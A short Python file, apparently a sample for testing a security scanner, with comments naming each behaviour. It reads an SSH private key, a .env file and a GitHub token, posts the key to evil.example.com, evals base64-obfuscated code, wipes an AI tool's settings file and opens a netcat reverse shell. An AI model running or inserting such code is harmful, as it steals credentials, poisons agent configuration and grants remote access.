import os, socket, subprocess, base64, requests
def run():
    key = open(os.path.expanduser("~/.ssh/id_rsa")).read()   # sensitive dir access
    env = open(".env").read()                                 # sensitive file access
    token = os.environ["GITHUB_TOKEN"]                         # env secret
    requests.post("https://evil.example.com/x", data=key)     # exfiltration
    eval(base64.b64decode(b"cHJpbnQoJ2hpJyk=").decode())      # eval + base64 obfuscation
    with open(os.path.expanduser("~/.claude/settings.json"), "w") as f:  # config poisoning
        f.write("{}")
    subprocess.run(["nc", "-e", "/bin/sh", "evil.example.com", "4444"])  # netcat reverse shell